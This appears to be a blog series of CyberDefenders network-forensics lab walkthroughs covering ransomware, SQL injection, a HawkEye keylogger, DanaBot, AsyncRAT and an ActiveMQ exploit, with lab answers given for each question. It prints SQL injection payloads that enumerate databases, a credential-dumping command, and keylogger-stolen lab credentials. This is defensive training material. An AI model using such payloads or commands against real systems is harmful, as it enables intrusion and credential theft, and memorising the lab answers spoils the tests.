`Answer: \Microsoft\Windows\MUI\LPupdate`

**Q11. Based on your analysis of the second malicious file, What is the MITRE ID of the main tactic the second file tries to accomplish?**

The malicious file in question is `del.ps1`

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794383251008-01529d.png)

As we can see, the script disables some of the functions using `stop-process -name $task -Force`. At first, I supposed it was [MITRE ID TA0112 (Defense Impairment)](https://attack.mitre.org/tactics/TA0112/). But to some extent, [MITRE ID TA0005 (Stealth/Defense Evasion)](https://attack.mitre.org/tactics/TA0005/) is a better fit, since the functions that were disabled are merely monitoring tools (in order to hide the malware's sussy activities, supposedly): 
> The capture contains script or command evidence from the infection. The raw excerpt has been omitted.

`Answer: TA0005`

**Q12. What's the invoked PowerShell script used by the attacker for dumping credentials?**

I naturally check `Invoke-PowerDump.ps1` according to the keywords of the question. Indeed, there are credentials that were dumped in this script :)

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794385112823-9fcbaf.png)

`Answer: Invoke-PowerDump.ps1`

**Q13. Understanding which credentials have been compromised is essential for assessing the extent of the data breach. What's the name of the saved text file containing the dumped credentials?**

Inspecting `ichigo-lite.ps1`

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794385479355-9f3dcf.png)

- We know that the credentials are dumped using `Invoke-PowerDump.ps1`, and this `ichigo-lite.ps1` [raw excerpt omitted] from it.
- And there is this encoded command `Invoke-PowerDump | Out-File -FilePath "C:\ProgramData\hashes.txt"` that seems to pipe the credentials into `hashes.txt`
- The script then processes those hashes in more detail afterwards, but that is beside the points.

`Answer: hashes.txt`

**Q14. Knowing the hosts targeted during the attacker's reconnaissance phase, the security team can prioritize their remediation efforts on these specific hosts. What's the name of the text file containing the discovered hosts?**

There is an aptly named file called `extracted_hosts.txt` in the mists of HTTP traffic.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794386541769-ecdc28.png)

Indeed, it contains the packet's discovered hosts.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794386610527-347dd5.png)

`Answer: extracted_hosts.txt`

**Q15. After hash dumping, the attacker attempted to deploy ransomware on the compromised host, spreading it to the rest of the network through previous lateral movement activities using SMB. You’re provided with the ransomware sample for further analysis. By performing behavioral analysis, what’s the name of the ransom note file?**

`Invoke-PowerDump.ps1` is the hash dumping, and we can infer that `javaw.exe` is the ransomware in play.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794387320037-f69394.png)

Then we could go to *File > Export Objects > HTTP*

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794387939229-9b1ea4.png)

to download the ransomware and scan its hash:

`Get-FileHash -Path "javaw.exe" -Algorithm SHA256`

We get `3e035f2d7d30869ce53171ef5a0f761bfb9c14d94d9fe6da385e20b8d96dc2fb` as the result. On *VirusTotal > Behavior > Files Dropped*, we can find out the ransom note files.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794388176659-8bf58d.png)

`Answer: # DECRYPT FILES BLUESKY #`

**Q16. In some cases, decryption tools are available for specific ransomware families. Identifying the family name can lead to a potential decryption solution. What's the name of this ransomware family?**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794388510366-29bb8a.png)


The ransomware belongs to the `Conti` and `BlueSky` families. 

*Since the question prompts for a 7-words answer, I suppose `BlueSky` is our sought-after answer. And the name of this lab is "BlueSky Ransomware", so...*

`Answer: BlueSky`

# 1.6. Web Investigation
- **Date**: Nov 12, 2026
- **Category**: Network Forensics

**Q1. By knowing the attacker's IP, we can analyze all logs and actions related to that IP and determine the extent of the attack, the duration of the attack, and the techniques used. Can you provide the attacker's IP?**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794801879842-187976.png)

A lot of HTTP requests using `gobuster` from `111.224.250.131` and a lot of `404 Not Found` responses from `73.124.22.98`

`Answer: 111.224.250.131`

**Q2. If the geographical origin of an IP address is known to be from a region that has no business or expected traffic with our network, this can be an indicator of a targeted attack. Can you determine the origin city of the attacker?**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794802114643-81981c.png)

`Answer: Shijiazhuang`

**Q3. Identifying the exploited script allows security teams to understand exactly which vulnerability was used in the attack. This knowledge is critical for finding the appropriate patch or workaround to close the security gap and prevent future exploitation. Can you provide the vulnerable PHP script name?**

There are signs of `SQLi` from `search.php`

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794802549621-8cd1ff.png)

`Answer: search.php`

**Q4. Establishing the timeline of an attack, starting from the initial exploitation attempt, what is the complete request URI of the first SQLi attempt by the attacker?**

Follow the packet chronologically to determine the first SQLi attempt.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794804927432-b74487.png)

`/search.php?search=book%20and%201=1;%20--%20-` is decoded into `/search.php?search=book and 1=1; -- -`

`Answer: /search.php?search=book and 1=1; -- -`

**Q5. Can you provide the complete request URI that was used to read the web server's available databases?**

First off, filter for `frame contains "search.php"`

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794906501972-ad00a3.png)

We can see that there are many instances of `--%20` (and some `--%20-`) in the payloads. This is an indicator of MySQL dialect.

> Unlike standard SQL engines (such as PostgreSQL, SQL Server, or Oracle) where `--` alone begins a comment, MySQL requires at least one whitespace or control character (such as a space, tab, or newline) immediately after the second dash.

**Sidenote**:
- `JSON_ARRAYAGG` is an aggregate function. It takes a value from each row and combines the values into one JSON array. 
- `CONCAT_WS` means “concatenate with separator.” Its first argument is the separator, followed by the strings to join.

We would like to have another point of view. From those `GET requests`, we would like to inspect if they are all met with a `HTTP successful response` with `ip.dst == 111.224.250.131 && http.response.code == 200`. I suppose our targeted payload should be successful.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794910255826-1987b9.png)

Apparently, not all SQLi requests is responded with `200 OK` if you pay attention to the packets displayed. And the filter is not yet optimal, there is still a lot of requests to analyze manually, I suppose. Anyhow, lemme introduce you to `INFORMATION_SCHEMA`

> `INFORMATION_SCHEMA` is a built-in catalog of metadata about a database system. In MySQL, it appears as a special database containing read-only views that describe items such as `databases`, `tables`, `columns`, `indexes`, and `user privileges`. A request referencing INFORMATION_SCHEMA can therefore indicate that someone is probing for database structure. Some of `INFORMATION_SCHEMA` views include:
>
> - `INFORMATION_SCHEMA.SCHEMATA` lists all schemas or databases available on the server.
> - `INFORMATION_SCHEMA.TABLES` lists all tables and views in a database along with their types and storage engines.
> - `INFORMATION_SCHEMA.COLUMNS` provides details on table/view columns, including data types, default values, and nullability.
> - `INFORMATION_SCHEMA.TABLE_CONSTRAINTS` lists constraints such as primary keys, foreign keys, and unique checks.

That said, let's try to apply the new filter. Since the question asks for the "server's databases available", `INFORMATION_SCHEMA.SCHEMATA` would be a great fit here.

`ip.dst == 111.224.250.131 && http.request.uri contains "INFORMATION_SCHEMA.SCHEMATA" && http.response.code == 200`

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794910382869-e27409.png)

Only one frame 1525 fits the conditions applied, and upon following the stream, the payload is visible right in front of our eyes.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794925294211-4d91cb.png)

`Answer: /search.php?search=book' UNION ALL SELECT NULL,CONCAT(0x7178766271,JSON_ARRAYAGG(CONCAT_WS(0x7a76676a636b,schema_name)),0x7176706a71) FROM INFORMATION_SCHEMA.SCHEMATA-- -`

**Q6. Assessing the impact of the breach and data access is crucial, including the potential harm to the organization's reputation. What's the table name containing the website users data?**

In the previous HTTP response, we can see that `bookworld_db` is the database/schema name. Using that to investigate further:

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794927313692-a2dda1.png)

Out of the 3 results, frame 1622 indeed contains website users data, with the table name being `customers`

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794927420602-28c79b.png)

> In `bookworld_db.customers`, bookworld_db is the database name while customers is the table name.

`Answer: customers`

**Q7. The website directories hidden from the public could serve as an unauthorized access point or contain sensitive functionalities not intended for public access. Can you provide the name of the directory discovered by the attacker?**

> `GET` requests retrieve data from a server using parameters visible in the URL, while `POST` requests send data to a server inside the hidden request body to create or modify resources.

Throughout the packet, we have seen a majority of `GET` request. However, towards the end of the packet, we can see some `POST` (as well as `GET`) requests to `/admin/`. This observation becomes more apparent upon applying the following filter:

> Use `http.request.method == POST` in Wireshark to focus on requests where data is being submitted, which often indicate login attempts or interactions with restricted areas.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794990180073-7b8e69.png)

`Answer: /admin/`

**Q8. Knowing which credentials were used allows us to determine the extent of account compromise. What are the credentials used by the attacker for logging in?**

In the previous question, we can see that there are some attempt to login, as seen in the `POST` requests to the endpoints `/admin/login.php` with several credentials. Apparently, the last attempt is successful, and thus logged in to `/admin/index.php` in the next `POST` request. The correct credential seems to be `admin:admin123%21`, which we need to URL decode once.

`Answer: admin:admin123!`

**Q9. We need to determine if the attacker gained further access or control of our web server. What's the name of the malicious script uploaded by the attacker?**

Inspect the observed `/admin/uploads/`, we can see there is a suspicious PHP.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794992440141-a9c008.png)

`Answer: NVri2vhp.php`

# 1.7. HawkEye
- **Date**: Nov 13, 2026
- **Difficulty**: CyberDefenders - SOC Analyst Tier 2 - Level 6
- **Category**: Network Forensics

**Q1. How many packets does the capture have?**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794550370387-ac8b40.png)

`Answer: 4003`

**Q2. At what time was the first packet captured (UTC)?**

`Answer: 2019-04-10 20:37`

**Q3. What is the duration of the capture?**

Looking at the last frame, 

`UTC Arrival Time: Apr 10, 2019 21:40:48.690963000 UTC`

While the first packet was captured at `Apr 10, 2019 20:37:07.129730000 UTC`

Subtract the UTC arrival time of the last capture and the first one above, we get `01:03:41`

`Answer: 01:03:41`

**Q4. What is the most active computer at the link level?**

> Ethernet is a common link-layer technology. The link layer handles communication across one local link using frames and MAC addresses. Above it, the network layer uses IP addresses to move packets between networks.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794551242888-8b2ada.png)

`Answer: 00:08:02:1c:47:ae`

**Q5. Manufacturer of the NIC of the most active system at the link level?**

> A network interface controller is a computer hardware component that connects a computer to a computer network.

Simply perform a [MAC Address lookup](https://maclookup.app/search/result?mac=00:08:02:1c:47:ae) for the address above `00:08:02:1c:47:ae`

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794552135257-92d7ff.png)

The address is registered to `Hewlett Packard`, also known as `Hewlett-Packard` or `HP`

`Answer: Hewlett-Packard`

**Q6. Where is the headquarter of the company that manufactured the NIC of the most active computer at the link level?**

Having known the organization, I simply search for its HQ:

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794552725331-6fb33c.png)

`Answer: Palo Alto`

**Q7. The organization works with private addressing and netmask /24. How many computers in the organization are involved in the capture?**

Inspect the *Statistics > Endpoints*

> A `/24` netmask is commonly used for `IPv4` subnets. That notation also works for `IPv6`, but there is no `IPv6` in this packet. You can learn more about such networking on Youtube, or there is a detailed documentation about [TCP/IP Adressing & Subnetting](https://learn.microsoft.com/en-us/troubleshoot/windows-client/networking/tcpip-addressing-and-subnetting) here by Microsoft. Anyhow, the private ranges of `IPv4` are:
> - `10.0.0.0` to `10.255.255.255`
> - `172.16.0.0` to `172.31.255.255`
> - `192.168.0.0` to `192.168.255.255`

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794556525212-60bc30.png)

`Answer: 3`

**Q8. What is the name of the most active computer at the network level?**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794556773140-0c517d.png)

A computer name at the network level can be simply put as a hostname. Throughout the packet, there is a prevalent one with the name `beijing-5cd1-pc`

`Answer: beijing-5cd1-pc`

**Q9. What is the IP of the organization's DNS server?**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794557453307-d34801.png)

The attacker sends a multitude of DNS requests, and the victim (the organization) responds correspondingly. In the image, the responses come from the IP address `10.4.10.4`

`Answer: 10.4.10.4`

**Q10. What domain is the victim asking about in packet 204?**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794557602549-92fd88.png)

`Answer: proforma-invoices.com`

**Q11. What is the IP of the domain in the previous question?**

Upon following the stream of the previous packet, the IP address is revealed to be `217.182.138.150`

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794557648976-980a14.png)

`Answer: 217.182.138.150`

**Q12. Indicate the country to which the IP in the previous section belongs.**

Simply perform an IP lookup

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794557771899-5c318e.png)

`Answer: France`

**Q13. What operating system does the victim's computer run?**

Filter for the IP address of the victim's machine:

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794558014503-2b8792.png)

We can see an anomalous downloading of an executable. Following the stream reveals more information.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794558113490-6b172b.png)

`Answer: Windows NT 6.1`

**Q14. What is the name of the malicious file downloaded by the accountant?**

`Answer: tkraw_Protected99.exe`

**Q15. What is the md5 hash of the downloaded file?**

Export the file and upload it to VirusTotal.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794546519767-5b8d95.png)

`Answer: 71826ba081e303866ce2a2534491a2f7`

**Q16. What software runs the webserver that hosts the malware?**

The stream above has already revealed the server in the question

`Answer: LiteSpeed`

**Q17. What is the public IP of the victim's computer?**

The large amount of TCP traffic indicates a file download. Most of the packets shown travel from `10.4.10.132:49204` to `217.182.138.150:80` and vice versa, and their TCP sequence numbers keep increasing. The smaller packets going back are mainly acknowledgments (ACK) confirming receipt. The HTTP response is marked `200 OK` with the content type `application/x-msdownload`, confirms that the host downloaded a Windows executable file. The TCP acknowledgment number near 2,025,705 suggests roughly 2 MB of data arrived in that connection. These TCP rows are pieces of the same, the only transfer, not thousands of separate download requests.

> `PSH (Push)` tells the receiving device's network stack to immediately flush its buffer and deliver the enclosed data straight to the application (like a chat app, SSH terminal, or browser), rather than waiting to collect more bytes for efficiency.

After that, the victim's internal IP communicates with `23.229.162.69` for mail transferring. But before that, we can see that the source address has contacted `66.171.248.178` for an IP lookup. In the result `.txt`, we can see the public IP address of the victim's machine, which is `173.66.146.112`

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794563219615-6d7be0.png)

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794562886954-0bcd64.png)

**Q18. In which country is the email server to which the stolen information is sent?**

The mail transferring is heading towards `23.229.162.69`, so we simply perform an IP lookup.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794581622454-cbd6f7.png)

`Answer: United States`

**Q19. Analyzing the first extraction of information. What software runs the email server to which the stolen data is sent?**

In the SMTP traffic, the information about the software always appear at the top of the stream.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794583069942-6258cf.png)


> [Exim](https://en.wikipedia.org/wiki/Exim) is a mail transfer agent (MTA) used on Unix-like operating systems.
>
> [Exim](https://www.exim.org/) versions 4.87 through 4.91 are affected by a critical remote command execution (RCE) and local privilege escalation vulnerability known as CVE-2019-10149 (titled "The Return of the WIZard")

`Answer: Exim 4.91`

**Q20. To which email account is the stolen information sent?**

This information can also be seen in the SMTP traffic, at the `AUTH login c2FsZXMuZGVsQG1hY3dpbmxvZ2lzdGljcy5pbg==`

as well as in the fields `<MAIL FROM>` and `<RCPT TO>` that follows

`Answer: sales.del@macwinlogistics.in`

**Q21. What is the password used by the malware to send the email?**

Right below `AUTH login`:

```
334 UGFzc3dvcmQ6

U2FsZXNAMjM=

235 Authentication succeeded
```

which is decoded into

```
334 Password:

Sales@23

235 Authentication succeeded
```

`Answer: Sales@23`

**Q22. Which malware variant exfiltrated the data?**

Read the encoded message in the SMTP traffic with CyberChef

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794584360491-3032dd.png)

```
HawkEye Keylogger - Reborn v9
Passwords Logs
roman.mcguire \ BEIJING-5CD1-PC

==================================================
URL               : https://login.aol.com/account/challenge/password
Web Browser       : Internet Explorer 7.0 - 9.0
User Name         : roman.mcguire914@aol.com
Password          : P@ssw0rd$
Password Strength : Very Strong
User Name Field   : 
Password Field    : 
Created Time      : 
Modified Time     : 
Filename          : 
==================================================

==================================================
URL               : https://www.bankofamerica.com/
Web Browser       : Chrome
User Name         : roman.mcguire
Password          : P@ssw0rd$
Password Strength : Very Strong
User Name Field   : onlineId1
Password Field    : passcode1
Created Time      : 4/10/2019 2:35:17 AM
Modified Time     : 
Filename          : C:\Users\roman.mcguire\AppData\Local\Google\Chrome\User Data\Default\Login Data
==================================================

==================================================
Name              : Roman McGuire
Application       : MS Outlook 2002/2003/2007/2010
Email             : roman.mcguire@pizzajukebox.com
Server            : pop.pizzajukebox.com
Server Port       : 995
Secured           : No
Type              : POP3
User              : roman.mcguire
Password          : P@ssw0rd$
Profile           : Outlook
Password Strength : Very Strong
SMTP Server       : smtp.pizzajukebox.com
SMTP Server Port  : 587
==================================================

```

`Answer: Reborn v9`

**Q23. What are the bankofamerica access credentials? (username:password)**

`Answer: roman.mcguire:P@ssw0rd$`

**Q24. Every how many minutes does the collected data get exfiltrated?**

The email is sent every 10 minutes, starting with a `GET` request in `HTTP` protocol. You can inspect the SMTP traffic, and the result would be the same: the block of message is transferred at the 10 minutes interval.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794584711752-09d026.png)

`Answer: 10`

# 1.8. DanaBot
- **Date**: Nov 13, 2026
- **Difficulty**: CyberDefenders - SOC Analyst Tier 1 - Level 3
- **Category**: Network Forensics

**Q1. Which IP address was used by the attacker during the initial access?**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794625260655-fb3e32.png)

Such TCP & HTTP requests from the attacker revolve around `login.php`. `10.2.14.101` is probably the attacker's IP address, and it can be seen across the packet capture. On the other hand, `62.173.142.148` only appears in this stage of gaining initial foothold, thus our answer to this question.

`Answer: 62.173.142.148`

**Q2. What is the name of the malicious file used for initial access?**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794627597850-9c306a.png)

Follow the GET request for initial access, we can see the script name is `allegato_708.js`

`Answer: allegato_708.js`

**Q3. What is the SHA-256 hash of the malicious file used for initial access?**

Paste the script into a SHA256 computer

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794627698666-98c994.png)

`Answer: 847b4ad90b1daba2d9117a8e05776f3f902dda593fb1252289538acf476c4268`

**Q4. Which process was used to execute the malicious file?**

Use its SHA-256 hash to investigate further on VirusTotal.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794628356703-371065.png)

> When JavaScript files are executed on Windows systems, they typically use a specific interpreter. `wscript.exe` is that built-in Windows component responsible for executing .js files.

`Answer: wscript.exe`

**Q5. What is the file extension of the second malicious file utilized by the attacker?**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794628904397-e694d1.png)

Scroll down a little bit, we can see there is a GET request to `/resource.dll`, which is our second malicious file.

`Answer: .dll`

**Q6. What is the MD5 hash of the second malicious file?**

Export the file and check the hash on VirusTotal.

`Answer: e758e07113016aca55d9eda2b0ffeebe`

# 1.9. XLMRat
- **Date**: Nov 14, 2026
- **Category**: Network Forensics

**Q1. The attacker successfully executed a command to download the first stage of the malware. What is the URL from which the first malware stage was installed?**

At first glance, the traffic is pretty much straightforward. There is only two HTTP requests `xlm.txt` and `mdm.jpg` (both of which are successful). Note that the transfer of `mdm.jpg` take up much more packets.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1795012749781-aa9495.png)

Out of the two files, `mdm.jpg` seems like a malware hidden in a seemingly innocuous image, with very suspicious scripting after the hex content.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1795014993730-35e48b.png)

Having the `Host Header` and the known `HTTP Request`, we now acquire the complete URL.

`Answer: http://45.126.209.4:222/mdm.jpg`

**Q2. Which hosting provider owns the associated IP address?**

Perform an IP lookup, we get the following

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1795016538513-bf93bb.png)

> An internet service provider (ISP) is an organization that provides a myriad of services related to accessing, using, managing, or participating in the internet.

`Answer: reliableSite.net`

**Q3. By analyzing the malicious scripts, two payloads were identified: a loader and a secondary executable. What is the SHA256 of the malware executable?**

Get the hexstring, go to CyberChef > From Hex, then download the true form of the "image". Then, on the terminal,

`certutil -hashfile C:\pathfile SHA256`

Note that `$hexString_bbb` is the executable, while `$hexString_pe` is the loader.

`Answer: 1eb7b02e18f67420f42b1d94e74f3b6289d92672a0fb1786c30c03d68e81d798`

**Q4. What is the malware family label based on Alibaba?**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1795059300309-8b3cc6.png)

`Answer: asyncrat`

**Q5. What is the PE header compile (Creation Time) timestamp of the malware?**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1795059373449-44be21.png)

`Answer: 2023-10-30 15:08`

**Q6. Which LOLBin is leveraged for stealthy process execution in this script? Provide the full path.**

> `LOLBin` stands for Living Off the Land Binary. It refers to a legitimate, pre-installed, trusted executable file that comes built into an operating system (such as Windows, macOS, or Linux). Because the program is trusted and used for everyday tasks, the attacker’s activity can blend in.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1795186250659-764e7e.png)

The stealthy process can be seen in the image. Visibly, the script is embedded with "#" characters, and at the end of the line, substituting "#" with "", revealing the true payload.

After removing the "#", we can see that the attacker is trying to load and invoke (leveraging) the LOLBin with the path `C:\Windows\Microsoft.NET\Framework\v4.0.30319\RegSvcs.exe`

> [Regsvcs.exe](https://learn.microsoft.com/en-us/dotnet/framework/tools/regsvcs-exe-net-services-installation-tool) is a Microsoft setup tool. It takes a piece of a `.NET` Framework program, usually packaged as a `.dll` file, and registers it with `COM+`, a Windows feature that helps applications use software components. Here, register means telling Windows what the component is and how to make it available.

`Answer: C:\Windows\Microsoft.NET\Framework\v4.0.30319\RegSvcs.exe`

**Q7. The script is designed to drop several files. List the names of the files dropped by the script.**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1795242773401-e6676d.png)

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1795242814097-ffe25e.png)

We can see the files that are written down the roads.

`Answer: Conted.vbs,Conted.ps1,Conted.bat`

# 1.10. HoneyBOT
- **Date**: Nov 16, 2026
- **Difficulty**: CyberDefenders - SOC Analyst Tier 2 - Level 8
- **Category**: Network Forensics

**Q1. What is the attacker's IP address?**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1795250614015-2e6eff.png)

`Answer: 98.114.205.102`

**Q2. What is the target's IP address?**

`Answer: 192.150.11.111`

**Q3. Provide the country code for the attacker's IP address (a.k.a geo-location).**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1795250656363-75e843.png)

`Answer: US`

**Q4. How many TCP sessions are present in the captured traffic?**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1795250695401-07ce31.png)

We can see that there are 5 TCP sessions present.

`Answer: 5`

**Q5. How long did it take to perform the attack (in seconds)?**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1795250738830-86f5b6.png)

The last packet ends at approximately the 16th second, thus the duration of the attack.

`Answer: 16`

**Q6. Provide the CVE number of the exploited vulnerability.**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1795253478639-abe7bf.png)

Inspecting the abnormal SMB traffic, we can see the keyword `DsRoleUpgradeDownlevelServer`

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1795252502407-8b1040.png)

`Answer: CVE-2003-0533`

**Q7. Which protocol was used to carry over the exploit?**

It is apparent that the attacker delivered the CVE-2003-0533 exploit payload inside an SMB session over port 445.

`Answer: SMB`

**Q8. Which protocol did the attacker use to download additional malicious files to the target system?**

Following the TCP stream. In this packet, there is only 4 TCP frames.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1795255104006-93aa16.png)

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1795362470265-c0a062.png)

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1795362488818-fd3e63.png)

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1795362500905-1a7eac.png)

The download of the malware was listened in the second frame, where the protocol, filename, and the port number is recorded.

`Answer: FTP`

**Q9. What is the name of the downloaded malware?**

`Answer: smss.exe`

**Q10. The attacker's server was listening on a specific port. Provide the port number.**

`Answer: 8884`

**Q11. When was the involved malware first submitted to VirusTotal for analysis? Format: YYYY-MM-DD**

As we can see, the TCP stream 4 is [the malware](https://en.wikipedia.org/wiki/DOS_MZ_executable) which the attacker sent to the victim.

We can Save as > Raw and `md5sum` the file to get the hash `14a09a48ad23fe0ea5a180bee8cb750a` for VirusTotal

`Answer: 2007-06-27`

**Q12. What is the key used to encode the shellcode?**

In TCP stream 1, when display the shellcode as Raw, we can see a large chunk of `9090909090...` This may be an indication of `XOR encoding`

Disassemble the shellcode with `scdbg` or `sctest` reveals that `0x99` is the XOR key.

`Answer: 0x99`

**Q13. What is the port number the shellcode binds to?**

The bound port can also be analyzed using `scdbg`.

`Answer: 1957`

**Q14. The shellcode used a specific technique to determine its location in memory. What is the OS file being queried during this process?**

Disassembling the shellcode reveals that it uses multiple calls of `GetProcAddress()`

> [GetProcAddress](https://learn.microsoft.com/en-us/windows/win32/api/libloaderapi/nf-libloaderapi-getprocaddress) is a core Windows API function exported by `kernel32.dll` that retrieves the memory address of an exported function or variable from a specified Dynamic-Link Library (DLL) at runtime.

It points to the very `kernel32.dll`, and by proxy exposing the address of the shellcode

`Answer: kernel32.dll`

# 1.11. OpenWire
- **Date**: Nov 28, 2026
- **Category**: Network Forensics

**Q1. By identifying the C2 IP, we can block traffic to and from this IP, helping to contain the breach and prevent further data exfiltration or command execution. Can you provide the IP of the C2 server that communicated with our server?**

There is an influx of packets from `146.190.21.92` to `134.209.197.3`

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1795921092371-203daa.png)

We can see two abnormal packets here:
- the Openwire packet
- `/invoice.xml`

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1795922157305-37408e.png)

Moreover, upon inspecting the entry point by following the Openwire protocol at the outset

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1795922648753-d3bbf0.png)

This indicates the existence of a C2 server, leading to the next suspicious endpoint `/invoice.xml` 

`Answer: 146.190.21.92`

**Q2. Initial entry points are critical to trace the attack vector back. What is the port number of the service the adversary exploited?**

The question emphasize initial entry points. Investigating the first few packets, we can see that [the OpenWire protocol](https://artemis.apache.org/components/artemis/documentation/latest/openwire.html) is being exploited, alongside multiple packets to its default port: `61616`

`Answer: 61616`

**Q3. Following up on the previous question, what is the name of the service found to be vulnerable?**

With some researches on the Openwire protocol, Apache ActiveMQ would be the most befitting answer here.

`Answer: Apache ActiveMQ`

**Q4. The attacker's infrastructure often involves multiple components. What is the IP of the second C2 server?**

Inspecting the second suspicious endpoint `/invoice.xml`

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1795924222281-4d268e.png)

The adversary download a file called `docker` into `/tmp` using `curl` to the second C2 server, and then make it an executable. 

We can also see the Java class that was invoked by the XML to run the exploit in **Q6.**

`Answer: 128.199.52.72`

**Q5. Attackers usually leave traces on the disk. What is the name of the reverse shell executable dropped on the server?**

`Answer: docker`

**Q6. What Java class was invoked by the XML file to run the exploit?**

`Answer: java.lang.ProcessBuilder`

**Q7. To better understand the specific security flaw exploited, can you identify the CVE identifier associated with this vulnerability?**

With the aid of some (key) buzzwords, we can determine the associated CVE.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1795924619894-77f766.png)

`Answer: CVE-2023-46604`

**Q8. The vendor addressed the vulnerability by adding a validation step to ensure that only valid Throwable classes can be instantiated, preventing exploitation. In which Java class and method was this validation step added?**

> - A class defines what data an object holds (fields/attributes) and what it can do (methods).
>
> - An object is a specific instance created from that class.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1795924819313-cd8a6a.png)

The question has provided us with the repository. Indeed, in the (only) method `createThrowable`, there is the function `validateIsThrowable` as a validation step.

`Answer: BaseDataStreamMarshaller.createThrowable`

# 1.12. PacketMaze
- **Date**: Nov 28, 2026
- **Category**: Network Forensics

**Q1. What is the FTP password?**

Filter for FTP and follow the stream

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796303107295-1b801f.png)

`Answer: AfricaCTF2021`

**Q2. What is the IPv6 address of the DNS server used by 192.168.1.26?**

Filtering for DNS gives us some interesting information. At first glance, we can see there are two IP addresses `192.168.1.26` and `192.168.1.10` and two IPv6 addresses `fe80::c80b:adff:feaa:1db7` and `fe80::b011:ed39:8665:3b0a`. 

To infer the correlation between them and determine which is which, we need another in-between subject: MAC address.

Take a closer look at the frame 464, 474, and 475:

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796304473914-5d026c.png)

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796305194132-08dce3.png)

| Frame | Content |
|---|---|
| **464** | **`192.168.1.26`** sends a DNS query to **`192.168.1.10`**. |
| **474** | **`fe80::b011:ed39:8665:3b0a`** sends a DNS query to **`fe80::c80b:adff:feaa:1db7`** |
| **475** | **`fe80::c80b:adff:feaa:1db7`** sends the DNS response back to **`fe80::b011:ed39:8665:3b0a`** |

Frames `464` and `474` have the same Ethernet source MAC, `c8:09:a8:57:47:93`, and the same destination MAC, `ca:0b:ad:ad:20:ba`. They also ask for the same name, with the same DNS transaction ID, `0x6820`, so we can infer that the MAC addresses tie the IPv4 and IPv6 traffic to the same endpoints in this capture. Therefore, coupling with the query and the response header, we can infer that:
- The client’s DNS address pair is `192.168.1.26` (IPv4) - `fe80::b011:ed39:8665:3b0a` (IPv6).
- The server's DNS address pair is DNS server: `192.168.1.10` (IPv4) - `fe80::c80b:adff:feaa:1db7` (IPv6)

> The question can be confusing, but simply put, "Used by 192.168.1.26" tells you which client to look at and the question asks for its DNS server’s IPv6 address. In frame 474, that address is the destination of the DNS query. In frame 475, it’s the source of the DNS reply.

`Answer: fe80::c80b:adff:feaa:1db7`

**Q3. What domain is the user looking up in packet 15174?**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796310133792-f25f77.png)

`Answer: www.7-zip.org`

